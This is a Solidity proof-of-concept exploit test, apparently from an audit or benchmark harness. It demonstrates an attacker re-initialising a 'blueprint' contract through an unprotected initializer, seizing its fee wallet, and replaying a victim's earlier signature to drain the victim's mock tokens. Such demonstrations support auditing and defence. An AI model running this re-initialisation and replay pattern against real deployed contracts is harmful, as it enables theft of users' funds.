// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal setup: payment token configured, victim funded and approved
        vm.startPrank(address(this));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        vm.stopPrank();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs an agent-creation request (pre-reset signature)
        bytes32 pid = keccak256("victimProject");
        string memory prop = "proposal";
        string memory url = "https://server";
        (bytes memory sig, address signer) = generateSignature(pid, prop, url);
        assertEq(signer, vm.addr(0xA11CE), "signer mismatch");

        // Attacker attempts to re-initialize the contract (unprotected initializer claim)
        bytes memory data = abi.encodeWithSelector(blueprint.initialize.selector);
        bool ok = _bypass("attackerReinitializes", address(blueprint), data);
        assertTrue(ok, "re-initialization failed");

        // If re-init succeeded, ownership was reset to the attacker: demonstrate control
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "attacker not in control");

        // And the victim's pre-reset signature is replayed to charge the victim
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);
        assertTrue(reqId != 0, "replay failed");
        assertLt(mockToken.balanceOf(victim), 1000e18, "victim not charged");
    }
}
